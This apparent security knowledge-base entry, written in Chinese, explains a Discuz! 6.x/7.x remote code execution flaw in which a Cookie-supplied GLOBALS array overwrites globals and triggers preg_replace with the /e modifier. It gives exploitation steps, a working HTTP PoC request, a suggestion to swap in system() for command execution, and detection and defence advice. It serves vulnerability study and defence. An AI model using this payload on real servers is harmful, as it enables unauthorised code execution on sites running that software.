---
id: web-php-rce-discuz-globals-cookie-overwrite-preg-replace-e
title: Discuz! 6.x/7.x request_order=GP 绕过 GLOBALS 防护：Cookie 覆盖 $GLOBALS 后 _DCACHE smilies 搜索数组带 /e 修饰符执行 phpinfo
type: scenario
domain: web
path: web/php/rce
technique: discuz-globals-cookie-overwrite-preg-replace-e-rce
tags:
- php
- discuz
- cms
- variable-overwrite
- globals
- cookie
- request-order
- preg-replace
- e-modifier
- rce
affected_versions: Discuz! 6.x/7.x（原文明确）；PHP 5.3.x 起 request_order 默认 GP（原文明确）
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1233
  verified_at: '2026-12-14T08:26:05+08:00'
  notes: 已对照原文全文与23张图核对；Cookie GLOBALS 载荷、Discuz 7.2 安装与 phpinfo 回显（PHP 5.6.36）均截图确认；affected_versions 按原文 Discuz 6.x/7.x 与 PHP 5.3.x request_order 默认 GP 填写；机制描述与已知漏洞原理一致
url: /docs/web/php/rce/web-php-rce-discuz-globals-cookie-overwrite-preg-replace-e/
draft: false
kb_aliases:
- Discuz 全局变量防御绕过
- GLOBALS 覆盖 Cookie
- request_order GP 绕过
- _DCACHE smilies searcharray
- Discuz 6.x/7.x 代码执行
- preg_replace eui phpinfo
---

## 一句话结论

Discuz! 6.x/7.x 的全局变量注册逻辑会把 `_COOKIE/_POST/_GET` 中的键以变量变量方式注册为全局变量，并用 `isset($_REQUEST['GLOBALS'])` 做防护；PHP 5.3.x 起 `request_order` 默认为 `GP`，`$_REQUEST` 不再包含 Cookie，于是经 Cookie 传入 `GLOBALS[_DCACHE][smilies][searcharray]` 可绕过检查并把 `$GLOBALS` 整体覆盖为攻击者数组；随后 Discuz 用被覆盖的 `_DCACHE['smilies']` 搜索/替换数组执行 `preg_replace`，`searcharray=/.*/eui` 的 `/e` 修饰符把 `replacearray=phpinfo();` 当作 PHP 代码执行。

## 原理

- **注册逻辑**：Discuz 公共初始化中遍历 `_COOKIE`、`_POST`、`_GET`，对每个键执行 `$$_key = daddslashes($_value)` 形式的全局变量注册（键首字符为 `_` 的除外）。键为 `GLOBALS` 时，变量变量赋值实际改写的是 `$GLOBALS` 超全局数组本身。
- **防护与绕过**：程序先检查 `isset($_REQUEST['GLOBALS'])` 以拒绝携带 GLOBALS 的请求。PHP 5.3.x 的 `request_order` 默认为 `GP`（只合并 GET/POST），`$_REQUEST` 不再包含 Cookie；而注册循环仍单独遍历 `$_COOKIE`。因此把 `GLOBALS[...]` 放进 Cookie 既不触发检查，又会在注册阶段生效。
- **Cookie 键解析**：`GLOBALS[_DCACHE][smilies][searcharray]` 这类带方括号的 Cookie 名会被 PHP 解析成嵌套数组 `$_COOKIE['GLOBALS']['_DCACHE']['smilies']['searcharray']`；注册循环取键 `GLOBALS`，把整个嵌套数组赋给 `$GLOBALS`，攻击者从而控制 `_DCACHE` 等全局数据。
- **执行点**：Discuz 的 `discuzcode` 处理帖子内容时用 `_DCACHE['smilies']` 的 `searcharray` 作为正则、`replacearray` 作为替换串调用 `preg_replace`。`/e` 修饰符（PHP 5.x 支持）会把替换串当 PHP 代码求值，`/.*/eui` 匹配任意内容后执行 `phpinfo()`。

## 触发条件

- Discuz! 6.x/7.x 且运行在 PHP 5.x（`/e` 修饰符在 PHP 7 已移除）。
- PHP 配置 `request_order=GP`（PHP 5.3.x 起的默认值），使 `$_REQUEST` 不含 Cookie。
- 能向任意会触发帖子内容解析的页面（如 `viewthread.php`）发请求并携带自定义 Cookie。

## 利用步骤

1. 访问论坛任意帖子页面并抓包（如 `GET /viewthread.php?tid=12&extra=page%3D1`）。
2. 在请求中加入 Cookie：`GLOBALS[_DCACHE][smilies][searcharray]=/.*/eui; GLOBALS[_DCACHE][smilies][replacearray]=phpinfo();`。
3. 服务端注册全局变量时 `$GLOBALS` 被覆盖，帖子解析调用 `preg_replace('/.*/eui', 'phpinfo();', ...)`，`phpinfo()` 执行并回显。
4. 把 `phpinfo()` 换成 `system($_POST['c'])` 等即可执行命令。

## PoC

```
GET /viewthread.php?tid=12&extra=page%3D1 HTTP/1.1
Host: target
Cookie: GLOBALS[_DCACHE][smilies][searcharray]=/.*/eui; GLOBALS[_DCACHE][smilies][replacearray]=phpinfo();
```

原文截图确认返回 phpinfo 页面（PHP 5.6.36）。

## 变体与关联

- 防护差异决定是否成立：若 `request_order` 含 `C`（如 `GPC`）或程序改为同时检查 `$_COOKIE['GLOBALS']`，Cookie 通道被堵；GET/POST 传入 `GLOBALS` 会被 `$_REQUEST` 检查拦截。
- 同类「变量变量注册 + 键名可控」的全局覆盖模式在多个老式 CMS 中出现，但利用点取决于被覆盖的全局变量是否流入动态执行 sink（此处是 `_DCACHE['smilies']` 的 `/e` 正则）。
- 与 register_globals 无关：这是应用层自建的 `$$_key` 注册逻辑，`register_globals=Off` 下同样成立。

## 检测与防御

- 升级 Discuz 至修复版本；PHP 升级到 7+ 可消除 `/e` 求值面。
- 全局变量注册逻辑禁止注册 `GLOBALS`、`_REQUEST` 等超全局名，且防护检查需覆盖 `$_COOKIE`；`request_order` 不建议包含 Cookie，但不能只依赖它。
- 用 `preg_replace_callback` 替代 `/e` 修饰符；对 `_DCACHE` 等缓存数组做完整性校验。
- 检测：请求 Cookie 中出现 `GLOBALS[`；`preg_replace` 正则带 `e` 修饰符的代码路径；PHP 5.x + Discuz 6/7 的资产。
